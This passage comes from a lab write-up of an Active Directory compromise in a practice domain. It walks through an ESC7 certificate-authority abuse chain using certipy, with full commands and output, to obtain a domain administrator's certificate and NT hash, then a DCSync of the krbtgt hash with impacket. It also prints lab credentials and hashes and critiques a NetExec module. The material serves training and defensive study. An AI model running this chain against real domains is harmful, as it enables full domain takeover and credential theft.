`Pwn3d!`. `m.pearson` is in the local Administrators group on SWIM-SRV, the certificate authority host. That is the last link before owning the CA. A local administrator on a machine that runs an Enterprise CA does not just administer the server; the CA's own management interfaces treat that logon context as privileged, which is the door into the next section.

<p align="center">
  <img src="images/07-s4-dcc2-swim-admin.png" alt="The m.pearson DCC2 hash, the hashcat -show line ending in 2silver, and the SWIM-SRV Pwn3d! local-administrator result" width="700">
  <br>
  <sub><i>Figure 7: The DCC2 crack to 2silver and the confirmation that m.pearson is local administrator on the CA host.</i></sub>
</p>

## 7. ESC7

Certificate-authority abuse usually starts with `certipy find -vulnerable`, which hunts for misconfigured templates. On this CA it returned nothing usable, and the shape of that nothing was the clue.

<pre>
certipy-ad find -u j.reed@tri.lab -p Utah123 -dc-ip 10.1.216.86 -ns 10.1.216.86 -target SWIM-SRV.tri.lab -target-ip 10.1.55.119 -vulnerable
</pre>

<pre>
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Retrieving CA configuration for 'tri-CA' via RRP
[*] Successfully retrieved CA configuration for 'tri-CA'
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : tri-CA
    DNS Name                            : SWIM-SRV.tri.lab
    Certificate Subject                 : CN=tri-CA, DC=tri, DC=lab
    Request Disposition                 : Issue
    Permissions
      Owner                             : TRI.LAB\Administrators
      Access Rights
        ManageCa                        : TRI.LAB\Administrators
                                          TRI.LAB\Domain Admins
                                          TRI.LAB\Enterprise Admins
        ManageCertificates              : TRI.LAB\Administrators
                                          TRI.LAB\Domain Admins
                                          TRI.LAB\Enterprise Admins
                                          TRI.LAB\Morgan Pearson
        Enroll                          : TRI.LAB\Authenticated Users
Certificate Templates                   : [!] Could not find any certificate templates
</pre>

The template line is a string, not the usual structured list: `[!] Could not find any certificate templates`. A template-centric scan cannot see CA-level abuse, so an empty template result means only that no ESC1 through ESC4 template is misconfigured. The real finding sits one block up. The CA's `ManageCertificates` access right lists `TRI.LAB\Morgan Pearson` directly. `m.pearson` is not a domain principal with template rights; he is a local Administrator on the CA server, and that local group membership is recorded there as `TRI.LAB\Administrators` on the CA object. In practice his management power comes from the Windows logon identity when he talks to the CA, which the CA trusts because the request arrives from an administrator of its own host. Holding `ManageCA` lets him add officers, and officers hold `ManageCertificates`. That is the ESC7 pattern: abuse of the CA's management roles, not of a template.

Before exercising ESC7 I fixed a clock problem and ran a sanity check. Kerberos is sensitive to clock drift, and the CA pulled from the LDAP certificate reported skew, so a PKINIT authentication failed with `KRB_AP_ERR_SKEW` until I synced to the DC.

<pre>
sudo rdate -n 10.1.216.86
</pre>

With the clock aligned, I requested a certificate for `m.pearson` through the default User template to confirm PKINIT worked end to end. The request returned Request ID 8, the authentication returned a TGT, and the DC handed back `m.pearson`'s own NT hash. That earlier pfx proved the authentication path was sound before I aimed ESC7 at a privileged account.

The ESC7 chain has six moves. First, add the officer. `m.pearson` already counts as an officer because of his CA-host local administrator context, so the call reports that rather than changing anything.

<pre>
certipy-ad ca -u m.pearson@tri.lab -p 2silver -dc-ip 10.1.216.86 -ns 10.1.216.86 -target SWIM-SRV.tri.lab -target-ip 10.1.55.119 -ca tri-CA -add-officer m.pearson
</pre>

<pre>
[*] User 'm.pearson' already has officer rights on 'tri-CA'
</pre>

Next, publish the built-in `SubCA` template. `SubCA` allows a requester to supply their own subject and SAN and to request client-authentication EKUs, which is exactly what is needed to mint a certificate for a different identity. It is normally restricted to Domain and Enterprise Admins, but an officer can make it issuable.

<pre>
certipy-ad ca -u m.pearson@tri.lab -p 2silver -dc-ip 10.1.216.86 -ns 10.1.216.86 -target SWIM-SRV.tri.lab -target-ip 10.1.55.119 -ca tri-CA -enable-template SubCA
</pre>

<pre>
[*] Successfully enabled 'SubCA' on 'tri-CA'
</pre>

Now request a certificate for `j.reed_adm`, a domain administrator, with a UPN SAN of `j.reed_adm@tri.lab`. The request is expected to be refused at issuance, because `m.pearson` is not a Domain Admin. The failure is the point: it leaves a pending request that an officer can approve. The `yes |` matters here. When certipy asks whether to save the private key, a piped or redirected standard input answers the default, which is N, and the key is discarded. Piping `yes` guarantees the key is kept, and without the key the certificate is useless.

<pre>
yes | certipy-ad req -u m.pearson@tri.lab -p 2silver -dc-ip 10.1.216.86 -ns 10.1.216.86 -target SWIM-SRV.tri.lab -target-ip 10.1.55.119 -ca tri-CA -template SubCA -upn j.reed_adm@tri.lab
</pre>

<pre>
[*] Requesting certificate via RPC
[*] Request ID is 9
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
</pre>

`CERTSRV_E_TEMPLATE_DENIED` is the expected refusal, and request 9 is now pending with its key saved. As an officer with `ManageCertificates`, `m.pearson` can approve the denied request. This is the self-approval step that makes ESC7 work: I author a request I am not entitled to enroll, then use the management role to grant it.

<pre>
certipy-ad ca -u m.pearson@tri.lab -p 2silver -dc-ip 10.1.216.86 -ns 10.1.216.86 -target SWIM-SRV.tri.lab -target-ip 10.1.55.119 -ca tri-CA -issue-request 9
</pre>

<pre>
[*] Successfully issued certificate request ID 9
</pre>

Now retrieve the issued certificate with the key that was saved at request time.

<pre>
certipy-ad req -u m.pearson@tri.lab -p 2silver -dc-ip 10.1.216.86 -ns 10.1.216.86 -target SWIM-SRV.tri.lab -target-ip 10.1.55.119 -ca tri-CA -retrieve 9 -out loot/j.reed_adm.pfx
</pre>

<pre>
[*] Retrieving certificate with ID 9
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'j.reed_adm@tri.lab'
[*] Saving certificate and private key to 'loot/j.reed_adm.pfx'
</pre>

Finally, use the certificate to authenticate as `j.reed_adm` over PKINIT and recover the NT hash.

<pre>
certipy-ad auth -pfx loot/j.reed_adm.pfx -dc-ip 10.1.216.86 -ns 10.1.216.86
</pre>

<pre>
[*] Certificate identities:
[*]     SAN UPN: 'j.reed_adm@tri.lab'
[*] Using principal: 'j.reed_adm@tri.lab'
[*] Trying to get TGT
[*] Got TGT
[*] Saving credential cache to 'j.reed_adm.ccache'
[*] Trying to retrieve NT hash for 'j.reed_adm'
[*] Got hash for 'j.reed_adm@tri.lab': aad3b435b51404eeaad3b435b51404ee:213846abdca7279a77229f6b422263fe
</pre>

That hash belongs to a domain administrator. The CA handed it to me on the strength of certificate-authority role abuse, and no template was ever misconfigured and no CA private key was ever stolen. Two operator details from this section are worth repeating. First, the missing `-target` flag. Certipy talks to the DC by default, and the CA's management RPC interface is not there. Without `-target SWIM-SRV.tri.lab -target-ip 10.1.55.119` the request dies with `Failed to resolve dynamic endpoint 91AE6020-9E3C-11CF-8D7C-00AA00C091BE: ept_s_not_registered`, the unmistakable sign that the CA is on a separate host from the DC. Second, the clock. Any PKINIT step after a machine reset needs `rdate -n` against the DC first, or the same `KRB_AP_ERR_SKEW` returns.

<p align="center">
  <img src="images/08-s5-esc7-chain.png" alt="The full ESC7 chain: officer check, SubCA enablement, the denied request 9, self-issue, retrieve, and the j.reed_adm authentication" width="700">
  <br>
  <sub><i>Figure 8: The ESC7 chain from find to a domain-admin certificate and the resulting j.reed_adm hash.</i></sub>
</p>

### A note on the NetExec adcs_exploit module

I also tried the `adcs_exploit` NetExec module to see whether automated ESC7 enumeration would have found this CA, and it surfaced three concrete limitations that mattered for how I read its output.

The module crashed while parsing the CA results. Certipy 5.1 returns the empty template section as the string `[!] Could not find any certificate templates`, but the module expects a dictionary keyed by template. When a CA has no enrollable templates to enumerate, the parser hits a string where it wants a mapping and raises `AttributeError: 'str' object has no attribute 'items'` at the template loop. The crash is noisy and the find output is still saved before it happens, but a run that ends in a traceback is easy to misread as "the CA has nothing".

The module's ESC7 check compares the CA's discretionary access control list against SIDs derived from LDAP. It looks for the caller's user SID, the caller's group membership from LDAP, and `Authenticated Users`. It does not consider the local `Administrators` SID of the CA host, `S-1-5-32-544`. `m.pearson`'s `ManageCA` power here comes from being a local administrator on the CA server, which never shows up as an LDAP-side group. The check can therefore report no ESC7 on a CA that is exploitable.

The auto-exploit path cannot finish this attack. Its ESC7 routine sets the request ID to nothing when it submits the certificate request, so the later issue step has no ID to approve. ESC7 depends on capturing the pending request's ID and feeding it back to the issue call, and the module drops it. Automated ESC7 cannot self-approve.

Manual ESC7 remained the working path. The module is still useful for grabbing the CA configuration, but the empty string, the missing local-admin SID, and the dropped request ID meant the exploit had to be driven by hand.

## 8. DCSync krbtgt

`j.reed_adm` is a domain administrator, which carries the replication rights needed to request account secrets directly from the DC. The clean way to run the DCSync is with the Kerberos credential cache that `certipy auth` already wrote, rather than pasting the LM and NT pair into a hash argument where it is easy to double up the halves.

<pre>
export KRB5CCNAME=$(pwd)/j.reed_adm.ccache
impacket-secretsdump -k -no-pass -just-dc-user krbtgt 'tri.lab/j.reed_adm@RUN-SRV.tri.lab' -dc-ip 10.1.216.86 -outputfile loot/krbtgt
</pre>

<pre>
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:3e51ec78e8a47ef55791dad0f752aa69:::
</pre>

The scope answer is the krbtgt NTLM hash:

<pre>
3e51ec78e8a47ef55791dad0f752aa69
</pre>

krbtgt holds the key that signs every ticket-granting ticket in the domain. With its NTLM hash in hand, an operator can forge tickets rather than request them, which is the reason it is the target and the reason it is rotated in pairs. The chain that reached it never touched krbtgt until the last line.

<p align="center">
  <img src="images/09-s6-krbtgt-dcsync.png" alt="The DCSync command against RUN-SRV and the recovered krbtgt:502:aad3b435b51404eeaad3b435b51404ee:3e51ec78e8a47ef55791dad0f752aa69::: line" width="700">
  <br>
  <sub><i>Figure 9: DCSync of krbtgt from the domain controller, the scope answer.</i></sub>
</p>

## What I learned

The dead ends were the technique. Testing CVE-2025-24054 first and watching it stay silent forced me to keep a second coercion primitive in my pocket and to read the failure as a fact about the environment rather than a dead stop. The `-usersfile` error on the roast taught me what that flag actually consumes, a lesson I would have missed by copying a working command. The auto-dump hang at "Calculating HashedBootKey from SAM" is the kind of stall that ends a run if the only known move is the default; the workaround of saving the hives and going offline is now a permanent part of how I approach that tool. The empty `find -vulnerable` output is the same lesson one layer up: an empty result is a signal to change the question, not to stop. Every one of these detours produced a method that generalizes to the next target.

CA-level abuse and template abuse are different games. ESC1 through ESC4 live in a template's issuance permissions and SAN handling, and they are what a template scanner hunts for. ESC7 lives in the CA's own management roles, `ManageCA` and `ManageCertificates`, which have nothing to do with any template. A CA can be fully exposed through those roles while every template looks clean, and `certipy find -vulnerable` will report nothing, because it asks a template-shaped question. The tell here was a string where a structure should be, and a name standing alone in the CA's `ManageCertificates` list. Reading the CA object as its own attack surface, separate from its templates, is the whole difference between seeing ESC7 and walking past it.

Chain trust matters more than any single exploit on this box. No step here was exotic. A weak password, a writable share, a missing signing requirement, a cached credential, a management role left wide, a replication right on a domain admin. Any one of them alone is a finding; strung together they are a full domain compromise. The path is a graph, and the operator's job is to keep a live list of every node's position and the edge each one opens. The relay worked because of where `e.ackerlund` sat, not because relaying is powerful in itself. The final hop worked because `j.reed_adm` already held the right that DCSync needs.

Attribution is a real attack surface, and it was the first one I touched. The lab named its theme, and a national-team roster published the athletes' names for anyone to read. Turning those names into `f.last` accounts took one awk line and five seconds of Kerbrute traffic. Username enumeration is often dismissed as a formality, but here it was the door: without those four accounts there is no no-pre-auth principal to roast, no user to hold the writable share, and no cached credential to find. Public data about people is part of the attack surface, and it is usually the part an organization cannot see it is leaking.

---

*Syntropy Security Field Manual — see companion docs.*
